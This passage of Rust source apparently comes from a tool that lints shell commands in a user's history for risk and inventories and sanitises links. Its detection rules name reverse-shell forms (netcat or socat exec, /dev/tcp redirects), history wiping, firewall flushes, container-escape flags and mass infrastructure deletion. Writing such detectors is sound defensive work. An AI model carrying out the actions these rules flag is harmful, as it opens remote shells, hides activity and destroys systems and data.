            if has_flag(args, 'e', "-e") || any_arg_contains(args, "--exec") {
                add(
                    ShellFindingKind::ReverseShell,
                    ShellSeverity::Critical,
                    Some(idx),
                );
            }
            if has_flag(args, 'l', "--listen") {
                add(
                    ShellFindingKind::NetworkListener,
                    ShellSeverity::High,
                    Some(idx),
                );
            }
        }
        if prog == "socat" {
            let joined = seg.raw_words.join(" ");
            if joined.contains("exec:") || joined.contains("system:") {
                add(
                    ShellFindingKind::ReverseShell,
                    ShellSeverity::Critical,
                    Some(idx),
                );
            }
            if joined.contains("listen") {
                add(
                    ShellFindingKind::NetworkListener,
                    ShellSeverity::High,
                    Some(idx),
                );
            }
        }
        if prog == "history" && has_flag(args, 'c', "-c") {
            add(
                ShellFindingKind::HistoryTamper,
                ShellSeverity::Medium,
                Some(idx),
            );
        }
        if (prog == "unset" && any_arg_contains(args, "histfile"))
            || seg.raw_words.iter().any(|w| {
                w.starts_with("histfile=") || w.starts_with("histsize=0") || w == "histfile"
            })
        {
            add(
                ShellFindingKind::HistoryTamper,
                ShellSeverity::Medium,
                Some(idx),
            );
        }
        if matches!(prog, "pip" | "pip3" | "npm" | "gem" | "cargo")
            && args.iter().any(|a| {
                a.starts_with("http://")
                    || a.starts_with("https://")
                    || a.starts_with("git+")
                    || a == "-g"
                    || a == "--global"
            })
            && any_arg_contains(args, "install")
        {
            add(
                ShellFindingKind::RemotePackageInstall,
                ShellSeverity::Medium,
                Some(idx),
            );
        }
        // Proof20 false-ready: destructive/infra commands
        // that previously linted clean.
        let high_or_critical = if seg.elevated {
            ShellSeverity::Critical
        } else {
            ShellSeverity::High
        };
        let arg = |n: usize| args.get(n).map(|a| a.as_str()).unwrap_or("");
        let system_path = |a: &str| {
            matches!(
                a,
                "/" | "/*" | "/etc" | "/usr" | "/var" | "/boot" | "/sys" | "/proc"
            ) || a.starts_with("/etc/")
                || a.starts_with("/usr/")
                || a.starts_with("/boot/")
                || a.starts_with("/var/log/")
                || a.starts_with("/sys/")
                || a.starts_with("/proc/")
        };
        if (matches!(prog, "iptables" | "ip6tables" | "iptables-legacy")
            && (has_flag(args, 'f', "--flush") || any_arg_contains(args, "--flush")))
            || (prog == "nft" && arg(0) == "flush")
            || (prog == "ufw" && arg(0) == "disable")
        {
            add(ShellFindingKind::FirewallFlush, high_or_critical, Some(idx));
        }
        if matches!(prog, "shutdown" | "reboot" | "poweroff" | "halt")
            || (prog == "systemctl"
                && matches!(arg(0), "stop" | "poweroff" | "reboot" | "halt" | "mask"))
            || (prog == "service" && matches!(arg(1), "stop" | "restart"))
            || (prog == "init" && matches!(arg(0), "0" | "6"))
        {
            add(
                ShellFindingKind::PowerState,
                if matches!(prog, "shutdown" | "reboot" | "poweroff" | "halt") {
                    high_or_critical
                } else {
                    ShellSeverity::Medium
                },
                Some(idx),
            );
        }
        if (matches!(prog, "killall" | "pkill")
            && (has_flag(args, '9', "--signal=9") || any_arg_contains(args, "sigkill")))
            || (prog == "kill" && args.iter().any(|a| a == "-1"))
        {
            add(
                ShellFindingKind::ProcessKill,
                ShellSeverity::High,
                Some(idx),
            );
        }
        if prog == "chown"
            && (has_flag(args, 'r', "--recursive"))
            && args.iter().any(|a| system_path(a))
        {
            add(
                ShellFindingKind::SystemPathTamper,
                high_or_critical,
                Some(idx),
            );
        }
        if matches!(prog, "mv" | "cp" | "install" | "ln") && args.iter().any(|a| system_path(a)) {
            add(
                ShellFindingKind::SystemPathTamper,
                high_or_critical,
                Some(idx),
            );
        }
        if prog == "truncate" && args.iter().any(|a| system_path(a)) {
            add(
                ShellFindingKind::SystemPathTamper,
                high_or_critical,
                Some(idx),
            );
        }
        if prog == "git"
            && ((arg(0) == "push"
                && (has_flag(args, 'f', "--force")
                    || any_arg_contains(args, "--force-with-lease")))
                || (arg(0) == "reset" && any_arg_contains(args, "--hard"))
                || (arg(0) == "clean"
                    && has_flag(args, 'f', "--force")
                    && (has_flag(args, 'd', "-d") || has_flag(args, 'x', "-x"))))
        {
            add(ShellFindingKind::ForcePush, ShellSeverity::High, Some(idx));
        }
        if matches!(prog, "docker" | "podman" | "nerdctl")
            && (any_arg_contains(args, "--privileged")
                || any_arg_contains(args, "--cap-add=sys_admin")
                || any_arg_contains(args, "--cap-add=all")
                || args
                    .iter()
                    .any(|a| a == "/:/host" || a.starts_with("/:/") || a == "--pid=host"))
        {
            add(
                ShellFindingKind::ContainerEscape,
                high_or_critical,
                Some(idx),
            );
        }
        if (prog == "kubectl" && arg(0) == "delete")
            || (prog == "terraform" && arg(0) == "destroy")
            || (prog == "helm" && matches!(arg(0), "uninstall" | "delete"))
            || (prog == "aws"
                && arg(0) == "s3"
                && ((arg(1) == "rm" && any_arg_contains(args, "--recursive"))
                    || (arg(1) == "rb" && any_arg_contains(args, "--force"))))
            || (prog == "gcloud" && any_arg_contains(args, "delete"))
            || (prog == "az" && any_arg_contains(args, "delete"))
        {
            add(ShellFindingKind::InfraDestroy, high_or_critical, Some(idx));
        }
        for target in &seg.redirects {
            if target.starts_with("/dev/sd")
                || target.starts_with("/dev/nvme")
                || target.starts_with("/dev/hd")
                || target.starts_with("/etc/")
                || target.starts_with("/boot/")
                || target.starts_with("/usr/")
                || target.starts_with("/var/log/")
                || target.starts_with("/sys/")
                || target.starts_with("/proc/")
            {
                add(
                    ShellFindingKind::RedirectToSystemPath,
                    ShellSeverity::High,
                    Some(idx),
                );
            }
            if target.contains("/dev/tcp/") || target.contains("/dev/udp/") {
                add(
                    ShellFindingKind::ReverseShell,
                    ShellSeverity::Critical,
                    Some(idx),
                );
            }
        }
    }

    let risk_score = findings
        .iter()
        .fold(0u32, |acc, f| acc.saturating_add(f.severity.points()))
        .min(100);
    let max_severity = findings.iter().map(|f| f.severity).max();
    let verdict = match max_severity {
        // A truncated parse is partial: never clean.
        None if parse.truncated || segment_truncated => ShellVerdict::Caution,
        None => ShellVerdict::NoFindings,
        Some(ShellSeverity::Critical) => ShellVerdict::Block,
        Some(ShellSeverity::High) => ShellVerdict::Dangerous,
        Some(_) => ShellVerdict::Caution,
    };
    let total_redirects = raw.iter().map(|s| s.redirects.len()).sum();
    Ok(ShellLintReport {
        segments: raw
            .iter()
            .map(|s| ShellSegment {
                program: s.program.clone(),
                arg_count: s.args.len(),
                env_assignments: s.env_assignments,
                redirects: s.redirects.len(),
                pipeline: s.pipeline,
                elevated: s.elevated,
            })
            .collect(),
        findings,
        risk_score,
        verdict,
        pipelines: if raw.is_empty() { 0 } else { pipelines },
        substitutions: parse.substitutions,
        quoted_args: parse.quoted_args,
        total_redirects,
        truncated: parse.truncated || segment_truncated,
    })
}

/// Lint one entry; sensitive entries are refused.
pub fn shell_lint_entry(entry: &Entry) -> Result<ShellLintReport, String> {
    check_entry(entry)?;
    shell_lint_text(&entry.text)
}

/// One flagged entry in a history shell-lint scan. Ids and
/// scores only -- no text, no arguments.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ShellHistoryHit {
    pub id: u64,
    pub risk_score: u32,
    pub verdict: ShellVerdict,
    pub finding_kinds: Vec<&'static str>,
}

/// History-wide shell-lint summary. Sensitive entries are
/// excluded before scanning and never counted.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ShellHistoryReport {
    pub scanned: usize,
    pub flagged: usize,
    pub blocked: usize,
    pub hits: Vec<ShellHistoryHit>,
    pub truncated: bool,
}

/// Scan non-sensitive history for shell-shaped entries with
/// at least one finding, worst first. `limit` bounds listed
/// hits (1..=MAX_LEAP16_LISTED).
pub fn shell_lint_history(history: &History, limit: usize) -> Result<ShellHistoryReport, String> {
    if limit == 0 || limit > MAX_LEAP16_LISTED {
        return Err(format!("limit must be 1..={MAX_LEAP16_LISTED}"));
    }
    let entries = visible_entries(history);
    let mut hits: Vec<ShellHistoryHit> = Vec::new();
    let mut blocked = 0usize;
    for entry in &entries {
        // Oversize entries are skipped, not scanned partly.
        if entry.text.len() > MAX_LEAP16_SCAN_BYTES {
            continue;
        }
        let Ok(report) = shell_lint_text(&entry.text) else {
            continue;
        };
        if report.findings.is_empty() {
            continue;
        }
        if report.verdict == ShellVerdict::Block {
            blocked = blocked.saturating_add(1);
        }
        let mut kinds: Vec<&'static str> = report.findings.iter().map(|f| f.kind.label()).collect();
        kinds.sort_unstable();
        kinds.dedup();
        hits.push(ShellHistoryHit {
            id: entry.id,
            risk_score: report.risk_score,
            verdict: report.verdict,
            finding_kinds: kinds,
        });
    }
    let flagged = hits.len();
    hits.sort_by(|a, b| b.risk_score.cmp(&a.risk_score).then(a.id.cmp(&b.id)));
    let truncated = hits.len() > limit;
    hits.truncate(limit);
    Ok(ShellHistoryReport {
        scanned: entries.len(),
        flagged,
        blocked,
        hits,
        truncated,
    })
}

// =====================================================================
// 2. Link inventory + canonicalisation + domain census
// =====================================================================

/// What sort of link was found.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum LinkKind {
    Web,
    Email,
    File,
    OtherScheme,
}

impl LinkKind {
    pub fn label(self) -> &'static str {
        match self {
            LinkKind::Web => "web",
            LinkKind::Email => "email",
            LinkKind::File => "file",
            LinkKind::OtherScheme => "other-scheme",
        }
    }
}

/// A noteworthy property of a canonicalised link.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum LinkFlag {
    TrackingParamsStripped,
    SensitiveParamsStripped,
    UserinfoStripped,
    IpHost,
    PunycodeHost,
    /// Non-ASCII host, or a host mixing Latin with Cyrillic /
    /// Greek letters: the classic homograph-spoof shape.
    HomographRisk,
    ShortenerHost,
    InsecureHttp,
    DefaultPortRemoved,
    FragmentRemoved,
    BareWww,
}

impl LinkFlag {
    pub fn label(self) -> &'static str {
        match self {
            LinkFlag::TrackingParamsStripped => "tracking-params-stripped",
            LinkFlag::SensitiveParamsStripped => "sensitive-params-stripped",
            LinkFlag::UserinfoStripped => "userinfo-stripped",
            LinkFlag::IpHost => "ip-host",
            LinkFlag::PunycodeHost => "punycode-host",
            LinkFlag::HomographRisk => "homograph-risk",
            LinkFlag::ShortenerHost => "shortener-host",
            LinkFlag::InsecureHttp => "insecure-http",
            LinkFlag::DefaultPortRemoved => "default-port-removed",
            LinkFlag::FragmentRemoved => "fragment-removed",
            LinkFlag::BareWww => "bare-www",
        }
    }
}

/// One deduplicated link in canonical form. Credentials and
/// sensitive query values never survive canonicalisation.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ExtractedLink {
    pub canonical: String,
    pub host: String,
    pub kind: LinkKind,
    pub occurrences: usize,
    pub flags: Vec<LinkFlag>,
}

/// Per-host link count.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct DomainCount {
    pub host: String,
    pub links: usize,
    pub occurrences: usize,
}

/// Link inventory for one text / entry.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LinkInventory {
    pub links: Vec<ExtractedLink>,
    /// Links found before deduplication (kept links only;
    /// anything sensitive-looking is dropped silently).
    pub total_found: usize,
    pub unique: usize,
    pub duplicates: usize,
    pub domains: Vec<DomainCount>,
    pub truncated: bool,
}

/// History-wide link census.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct LinkCensus {
    pub scanned_entries: usize,
    pub entries_with_links: usize,
    pub total_found: usize,
    pub unique: usize,
    pub domains: Vec<DomainCount>,
    pub flagged_links: usize,
    pub truncated: bool,
}

const TRACKING_PARAMS: &[&str] = &[
    "fbclid",
    "gclid",
    "dclid",
    "msclkid",
    "mc_cid",
    "mc_eid",
    "igshid",
    "ref_src",
    "ref_url",
    "_hsenc",
    "_hsmi",
    "vero_id",
    "yclid",
    "twclid",
    "li_fat_id",
    "mkt_tok",
    "oly_anon_id",
    "oly_enc_id",
    "__s",
    "rb_clickid",
    "s_cid",
    "wickedid",
];
const SENSITIVE_PARAMS: &[&str] = &[
    "token",
    "access_token",
    "refresh_token",
    "id_token",
    "api_key",
    "apikey",
    "key",
    "secret",
    "password",
    "passwd",
    "pwd",
    "auth",
    "authorization",
    "session",
    "sessionid",
    "sid",
    "signature",
    "sig",
    "awsaccesskeyid",
    "x-amz-signature",
    "x-amz-credential",
    "x-amz-security-token",
    "private_key",
    "client_secret",
    // One-time / action-link material and identifiers
    // that ride in query strings: verification and reset
    // codes, invites, magic-link and confirmation
    // tokens, OAuth state/nonce, and the email address a
    // link was minted for.
    "code",
    "otp",
    "totp",
    "invite",
    "invitation",
    "email",
    "reset",
    "verify",
    "verification",
    "confirm",
    "confirmation",
    "nonce",
    "state",
    "ticket",
    "credential",
    "credentials",
    "bearer",
    "jwt",
    "magic",
    "magic_link",
    "activation",
    "unsubscribe",
    "recovery",
    "login_hint",
];
const SHORTENER_HOSTS: &[&str] = &[
    "bit.ly",
    "t.co",
    "tinyurl.com",
    "goo.gl",
    "ow.ly",
    "is.gd",
    "buff.ly",
    "rebrand.ly",
    "cutt.ly",
    "rb.gy",
    "shorturl.at",
    "tiny.cc",
    "s.id",
    "bl.ink",
];

fn is_tracking_param(key_lower: &str) -> bool {
    key_lower.starts_with("utm_") || TRACKING_PARAMS.contains(&key_lower)
}
fn is_sensitive_param(key_lower: &str) -> bool {
    SENSITIVE_PARAMS.contains(&key_lower)
        || key_lower.ends_with("_token")
        || key_lower.ends_with("_secret")
        || key_lower.ends_with("_password")
        || key_lower.ends_with("_code")
        || key_lower.ends_with("_otp")
        || key_lower.contains("token")
        || key_lower.contains("secret")
        || key_lower.contains("password")
        || key_lower.contains("passwd")
}

/// Fully percent-decode a query key for comparison, up
/// to three rounds, so a double-encoded sensitive name
/// (`%2574oken` -> `%74oken` -> `token`) cannot slip
/// past the sensitive-parameter list. Comparison only;
/// the decoded form is never emitted.
fn percent_decode_key(key: &str) -> String {
    let mut current = key.to_string();
    for _ in 0..3 {
        let bytes = current.as_bytes();
        let mut out = String::with_capacity(current.len());
        let mut i = 0;
        let mut changed = false;
        while i < bytes.len() {
            if bytes[i] == b'%'
                && i + 2 < bytes.len()
                && (bytes[i + 1] as char).is_ascii_hexdigit()
                && (bytes[i + 2] as char).is_ascii_hexdigit()
            {
                if let Ok(byte) = u8::from_str_radix(&current[i + 1..i + 3], 16) {
                    out.push(byte as char);
                    i += 3;
                    changed = true;
                    continue;
                }
            }
            let ch_len = current[i..]
                .chars()
                .next()
                .map(|c| c.len_utf8())
                .unwrap_or(1);
            out.push_str(&current[i..i + ch_len]);
            i += ch_len;
        }
        current = out;
        if !changed {
            break;
        }
    }
    current
}

/// Trim prose punctuation glued to the end of a bare URL,
/// respecting balanced parentheses/brackets.
fn trim_link_tail(raw: &str) -> &str {
    let mut s = raw;
    loop {
        let Some(last) = s.chars().last() else {
            return s;
        };
        let cut = match last {
            '.' | ',' | ';' | ':' | '!' | '?' | '\'' | '"' | '>' | '|' => true,
            ')' => s.matches('(').count() < s.matches(')').count(),
            ']' => s.matches('[').count() < s.matches(']').count(),
            '}' => s.matches('{').count() < s.matches('}').count(),
            _ => false,
        };
        if !cut {
            return s;
        }
        s = &s[..s.len() - last.len_utf8()];
    }
}

/// Collect candidate link strings from text: `href="..."`,
/// Markdown `](...)`, `<autolinks>`, bare scheme URLs,
/// `www.` hosts and bare email addresses. Char-scanned,
/// bounded, no regex.
fn link_candidates(text: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let lower = lower_capped(text, MAX_LEAP16_SCAN_BYTES);
    // href= / src= attribute values (original-case text is
    // indexed via the lowercased copy only for finding the
    // attribute name; values are read from the original at
    // the same char positions when lengths agree, else from
    // the lowercased copy -- URLs canonicalise host/scheme
    // case anyway, and paths are case-sensitive but a
    // lowercased path is still a faithful inventory key).
    for attr in ["href=", "src="] {
        let mut start = 0usize;
        while let Some(pos) = lower[start..].find(attr) {
            let after = start + pos + attr.len();
            let rest = &lower[after..];
            let mut chars = rest.chars();
            if let Some(q @ ('"' | '\'')) = chars.next() {
                let value: String = chars.take_while(|c| *c != q).take(2048).collect();
                if !value.is_empty() && out.len() < 1024 {
                    out.push(value);
                }
            }
            start = after;
            if out.len() >= 1024 {
                break;
            }
        }
    }
    // Markdown ](target) and <autolink>.
    {
        let chars: Vec<char> = text.chars().collect();
        let mut i = 0usize;
        while i < chars.len() && out.len() < 1024 {
            if chars[i] == ']' && i + 1 < chars.len() && chars[i + 1] == '(' {
                let mut j = i + 2;
                let mut value = String::new();
                let mut depth = 1usize;
                while j < chars.len() && value.len() < 2048 {
                    let c = chars[j];
                    if c == '(' {
                        depth += 1;
                    } else if c == ')' {
                        depth = depth.saturating_sub(1);
                        if depth == 0 {
                            break;
                        }
                    }
                    if c.is_whitespace() && depth == 1 {
                        break;
                    }
                    value.push(c);
                    j += 1;
                }
                let value = value.trim_matches(|c| c == '<' || c == '>').to_string();
                if !value.is_empty() {
                    out.push(value);
                }
                i = j;
            } else if chars[i] == '<' {
                let mut j = i + 1;
                let mut value = String::new();
                while j < chars.len() && chars[j] != '>' && value.len() < 2048 {
                    if chars[j].is_whitespace() {
                        value.clear();
                        break;
                    }
                    value.push(chars[j]);
                    j += 1;
                }
                if value.contains("://") || value.contains('@') {
                    out.push(value);
                }
                i = j.saturating_add(1).min(chars.len());
            } else {
                i += 1;
            }
        }
    }
    // Bare tokens, skipping ones already captured as
    // href/src values, Markdown targets or autolinks (the
    // character before the token gives those away).
    {
        let chars: Vec<char> = text.chars().collect();
        let mut i = 0usize;
        while i < chars.len() && out.len() < 1024 {
            let c = chars[i];
            if c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '|' | '`') {
                i += 1;
                continue;
            }
            let start = i;
            let mut token = String::new();
            while i < chars.len()
                && !chars[i].is_whitespace()
                && !matches!(chars[i], '"' | '\'' | '<' | '>' | '|' | '`')
            {
                if token.len() < 4096 {
                    token.push(chars[i]);
                }
                i += 1;
            }
            let prev: String = chars[start.saturating_sub(8)..start].iter().collect();
            let structured = prev.ends_with("href=\"")
                || prev.ends_with("href='")
                || prev.ends_with("src=\"")
                || prev.ends_with("src='")
                || prev.ends_with("](")
                || prev.ends_with('<');
            if structured {
                continue;
            }
            let token = token.trim_start_matches(|c| matches!(c, '(' | '[' | '{'));
            let token = trim_link_tail(token);
            if token.len() < 4 || token.len() > 2048 {
                continue;
            }
            let lt = lower_capped(token, 2048);
            if lt.starts_with("http://")
                || lt.starts_with("https://")
                || lt.starts_with("ftp://")
                || lt.starts_with("file://")
                || lt.starts_with("mailto:")
                || lt.starts_with("www.")
                || is_email_shape(token)
            {
                out.push(token.to_string());
            }
        }
    }
    out
}

fn is_email_shape(token: &str) -> bool {
    let mut parts = token.splitn(2, '@');
    let (Some(local), Some(domain)) = (parts.next(), parts.next()) else {
        return false;
    };
    !local.is_empty()
        && local.len() <= 64
        && domain.contains('.')
        && domain.len() <= 253
        && !domain.starts_with('.')
        && !domain.ends_with('.')
        && token
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '@' | '.' | '-' | '_' | '+' | '%'))
}

/// Percent-normalise a path/query component: decode
/// percent-encoded *unreserved* bytes, uppercase the hex of
/// everything else. Invalid sequences pass through.
fn percent_normalise(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && (bytes[i + 1] as char).is_ascii_hexdigit()
            && (bytes[i + 2] as char).is_ascii_hexdigit()
        {
            let hex = &s[i + 1..i + 3];
            if let Ok(byte) = u8::from_str_radix(hex, 16) {
                let c = byte as char;
                if c.is_ascii_alphanumeric() || matches!(c, '-' | '.' | '_' | '~') {
                    out.push(c);
                } else {
                    out.push('%');
                    out.push_str(&hex.to_ascii_uppercase());
                }
                i += 3;
                continue;
            }
        }
        // Copy one whole char (byte index i is always on a
        // boundary: we only advance past ASCII or whole
        // chars).
        let ch_len = s[i..].chars().next().map(|c| c.len_utf8()).unwrap_or(1);
        out.push_str(&s[i..i + ch_len]);
        i += ch_len;
    }
    out
}

/// Resolve `.` / `..` path segments without escaping root.
fn normalise_path(path: &str) -> String {
    if path.is_empty() {
        return "/".to_string();
    }
    // Trailing slashes are not part of link identity here
    // (except the root itself), so /b and /b/ dedupe.
    let mut segments: Vec<&str> = Vec::new();
    for seg in path.split('/') {
        match seg {
            "" | "." => {}
            ".." => {
                segments.pop();
            }
            other => segments.push(other),
        }
    }
    let mut out = String::from("/");
    out.push_str(&segments.join("/"));
    out
}

fn host_is_ip(host: &str) -> bool {
    if host.starts_with('[') && host.ends_with(']') {
        return true; // IPv6 literal
    }
    let parts: Vec<&str> = host.split('.').collect();
    parts.len() == 4
        && parts.iter().all(|p| {
            !p.is_empty()
                && p.len() <= 3
                && p.chars().all(|c| c.is_ascii_digit())
                && p.parse::<u16>().map(|v| v <= 255).unwrap_or(false)
        })
}

fn host_homograph_risk(host: &str) -> bool {
    let mut latin = false;
    let mut cyrillic = false;
    let mut greek = false;
    let mut non_ascii = false;
    for c in host.chars() {
        if !c.is_ascii() {
            non_ascii = true;
        }
        match c as u32 {
            0x41..=0x5A | 0x61..=0x7A | 0xC0..=0x24F => latin = true,
            0x400..=0x4FF => cyrillic = true,
            0x370..=0x3FF => greek = true,
            _ => {}
        }
    }
    non_ascii || (latin && (cyrillic || greek))
}

/// Canonicalise one candidate. Returns `None` for anything
/// that is not a recognisable link or whose canonical form
/// still looks sensitive (dropped silently by callers).
fn canonicalise_link(raw: &str) -> Option<ExtractedLink> {
    let raw = trim_link_tail(raw.trim());
    if raw.is_empty() || raw.len() > 2048 {
        return None;
    }
    let mut flags: Vec<LinkFlag> = Vec::new();
    let mut flag = |f: LinkFlag| {
        if !flags.contains(&f) {
            flags.push(f);
        }
    };
    // Bare email.
    if !raw.contains("://")
        && !raw.to_ascii_lowercase().starts_with("mailto:")
        && is_email_shape(raw)
    {
        let (local, domain) = raw.split_once('@')?;
        let host = domain.trim_end_matches('.').to_ascii_lowercase();
        let canonical = format!("mailto:{local}@{host}");
        return Some(ExtractedLink {
            canonical,
            host,
            kind: LinkKind::Email,
            occurrences: 1,
            flags,
        });
    }
    let (scheme, rest, bare_www) = if let Some((s, r)) = raw.split_once("://") {
        (s.to_ascii_lowercase(), r.to_string(), false)
    } else if lower_capped(raw, 16).starts_with("www.") {
        flag(LinkFlag::BareWww);
        ("https".to_string(), raw.to_string(), true)
    } else if let Some(r) = raw
        .get(..7)
        .filter(|p| p.eq_ignore_ascii_case("mailto:"))
        .map(|_| &raw[7..])
    {
        let addr = r.split('?').next().unwrap_or(r);
        if !is_email_shape(addr) {
            return None;
        }
        let (local, domain) = addr.split_once('@')?;
        let host = domain.trim_end_matches('.').to_ascii_lowercase();
        let canonical = format!("mailto:{local}@{host}");
        return Some(ExtractedLink {
            canonical,
            host,
            kind: LinkKind::Email,
            occurrences: 1,
            flags,
        });
    } else {
        return None;
    };
    let _ = bare_www;
    if scheme.is_empty()
        || scheme.len() > 32
        || !scheme
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
    {
        return None;
    }
    // Fragment is never part of identity here.
    let (rest, had_fragment) = match rest.split_once('#') {
        Some((before, _)) => (before.to_string(), true),
        None => (rest, false),
    };
    if had_fragment {
        flag(LinkFlag::FragmentRemoved);
    }
    let (authority_path, query) = match rest.split_once('?') {
        Some((a, q)) => (a.to_string(), Some(q.to_string())),
        None => (rest, None),
    };
    let (authority, path) = match authority_path.find('/') {
        Some(pos) => (
            authority_path[..pos].to_string(),
            authority_path[pos..].to_string(),
        ),
        None => (authority_path, String::new()),
    };
    // Userinfo (possibly credentials) is stripped, always.
    let hostport = match authority.rsplit_once('@') {
        Some((_, hp)) => {
            flag(LinkFlag::UserinfoStripped);
            hp.to_string()
        }
        None => authority,
    };
    let (host_raw, port) = if hostport.starts_with('[') {
        match hostport.find(']') {
            Some(end) => {
                let host = hostport[..=end].to_string();
                let port = hostport[end + 1..]
                    .strip_prefix(':')
                    .and_then(|p| p.parse::<u32>().ok());
                (host, port)
            }
            None => return None,
        }
    } else {
        match hostport.rsplit_once(':') {
            Some((h, p)) if !p.is_empty() && p.chars().all(|c| c.is_ascii_digit()) => {
                (h.to_string(), p.parse::<u32>().ok())
            }
            _ => (hostport, None),
        }
    };
    let host = host_raw.trim_end_matches('.').to_lowercase();
    if host.is_empty()
        || host.len() > 253
        || host.chars().any(|c| c.is_whitespace() || c.is_control())
    {
        return None;
    }
    let default_port = match scheme.as_str() {
        "http" | "ws" => Some(80),
        "https" | "wss" => Some(443),
        "ftp" => Some(21),
        _ => None,
    };
    let port_suffix = match port {
        Some(p) if Some(p) == default_port => {
            flag(LinkFlag::DefaultPortRemoved);
            String::new()
        }
        Some(p) if p <= 65_535 => format!(":{p}"),
        Some(_) => return None,
        None => String::new(),
    };
    if scheme == "http" {
        flag(LinkFlag::InsecureHttp);
    }
    if host_is_ip(&host) {
        flag(LinkFlag::IpHost);
    }
    if host.split('.').any(|label| label.starts_with("xn--")) {
        flag(LinkFlag::PunycodeHost);
    }
    if host_homograph_risk(&host) {
        flag(LinkFlag::HomographRisk);
    }
    if SHORTENER_HOSTS.contains(&host.as_str()) {
        flag(LinkFlag::ShortenerHost);
    }
    let path = normalise_path(&percent_normalise(&path));
    // Action-link path tokens: `/reset/<token>`,
    // `/invite/<token>`, `/magic-link/<token>` and kin
    // carry the credential in the path, not the query.
    // The segment after an action segment is replaced,
    // so canonical identity never retains it.
    let path = {
        const ACTION_SEGMENTS: &[&str] = &[
            "reset",
            "invite",
            "invitation",
            "verify",
            "verification",
            "confirm",
            "confirmation",
            "magic",
            "magic-link",
            "token",
            "password",
            "activate",
            "activation",
            "unsubscribe",
            "recover",
            "recovery",
            "auth",
        ];
        let mut segments: Vec<String> = path.split('/').map(str::to_string).collect();
        let mut redacted = false;
        for idx in 0..segments.len().saturating_sub(1) {
            if ACTION_SEGMENTS.contains(&segments[idx].to_ascii_lowercase().as_str())
                && !segments[idx + 1].is_empty()
            {
                segments[idx + 1] = "redacted".to_string();
                redacted = true;
            }
        }
        if redacted {
            flag(LinkFlag::SensitiveParamsStripped);
        }
        segments.join("/")
    };
    // Query: strip tracking + sensitive params, sort the
    // rest for a stable identity.
    let mut kept: Vec<String> = Vec::new();
    if let Some(query) = query {
        // `;` is a query separator too (some frameworks
        // emit `?a=1;token=…`); splitting only on `&`
        // kept the whole tail as one innocent pair.
        for pair in query.split(['&', ';']).take(128) {
            if pair.is_empty() {
                continue;
            }
            let key = pair.split('=').next().unwrap_or(pair);
            let key_lower = percent_decode_key(key).to_ascii_lowercase();
            if is_tracking_param(&key_lower) {
                flag(LinkFlag::TrackingParamsStripped);
                continue;
            }
            if is_sensitive_param(&key_lower) {
                flag(LinkFlag::SensitiveParamsStripped);
                continue;
            }
            kept.push(percent_normalise(pair));
        }
    }
    kept.sort();
    kept.dedup();
    let query_suffix = if kept.is_empty() {
        String::new()
    } else {
        format!("?{}", kept.join("&"))
    };
    // No looks_sensitive re-check on the canonical form: a
    // bare URL token trips that detector's long-mixed-token
    // heuristic, and protection here is the input/entry
    // sensitive gate plus the credential and sensitive
    // -parameter stripping above.
    let canonical = format!("{scheme}://{host}{port_suffix}{path}{query_suffix}");
    let kind = match scheme.as_str() {
        "http" | "https" | "ftp" | "ws" | "wss" => LinkKind::Web,
        "file" => LinkKind::File,
        _ => LinkKind::OtherScheme,
    };
    Some(ExtractedLink {
        canonical,
        host,
        kind,
        occurrences: 1,
        flags,
    })
}

fn domain_census(links: &[ExtractedLink]) -> Vec<DomainCount> {
    let mut map: HashMap<String, (usize, usize)> = HashMap::new();
    for link in links {
        let entry = map.entry(link.host.clone()).or_insert((0, 0));
        entry.0 = entry.0.saturating_add(1);
        entry.1 = entry.1.saturating_add(link.occurrences);
    }
    let mut domains: Vec<DomainCount> = map
        .into_iter()
        .map(|(host, (links, occurrences))| DomainCount {
            host,
            links,
            occurrences,
        })
        .collect();
    domains.sort_by(|a, b| {
        b.occurrences
            .cmp(&a.occurrences)
            .then_with(|| a.host.cmp(&b.host))
    });
    domains.truncate(MAX_LEAP16_LISTED);
    domains
}

/// Inventory every link in a text, canonicalised and
/// deduplicated. Sensitive-looking input is refused.
pub fn extract_links_text(text: &str) -> Result<LinkInventory, String> {
    check_text(text)?;
    let mut by_canonical: HashMap<String, ExtractedLink> = HashMap::new();
    let mut order: Vec<String> = Vec::new();
    let mut total_found = 0usize;
    for candidate in link_candidates(text) {
        let Some(link) = canonicalise_link(&candidate) else {
            continue;
        };
        total_found = total_found.saturating_add(1);
        match by_canonical.get_mut(&link.canonical) {
            Some(existing) => {
                existing.occurrences = existing.occurrences.saturating_add(1);
                for f in link.flags {
                    if !existing.flags.contains(&f) {
                        existing.flags.push(f);
                    }
                }
            }
            None => {
                order.push(link.canonical.clone());
                by_canonical.insert(link.canonical.clone(), link);
            }
        }
    }
    let unique = order.len();
    let mut links: Vec<ExtractedLink> = order
        .iter()
        .filter_map(|k| by_canonical.get(k).cloned())
        .collect();
    links.sort_by(|a, b| {
        b.occurrences
            .cmp(&a.occurrences)
            .then_with(|| a.canonical.cmp(&b.canonical))
    });
    let domains = domain_census(&links);
    let truncated = links.len() > MAX_LEAP16_LISTED;
    links.truncate(MAX_LEAP16_LISTED);
    Ok(LinkInventory {
        links,
        total_found,
        unique,
        duplicates: total_found.saturating_sub(unique),
        domains,
        truncated,
    })
}

/// Inventory one entry's links; sensitive entries refused.
pub fn extract_links_entry(entry: &Entry) -> Result<LinkInventory, String> {
    check_entry(entry)?;
    extract_links_text(&entry.text)
}

/// Census links across non-sensitive history. Sensitive
/// entries are excluded before scanning and never counted.
pub fn link_census_history(history: &History) -> LinkCensus {
    let entries = visible_entries(history);
    let mut all: HashMap<String, ExtractedLink> = HashMap::new();
    let mut total_found = 0usize;
    let mut entries_with_links = 0usize;
    for entry in &entries {
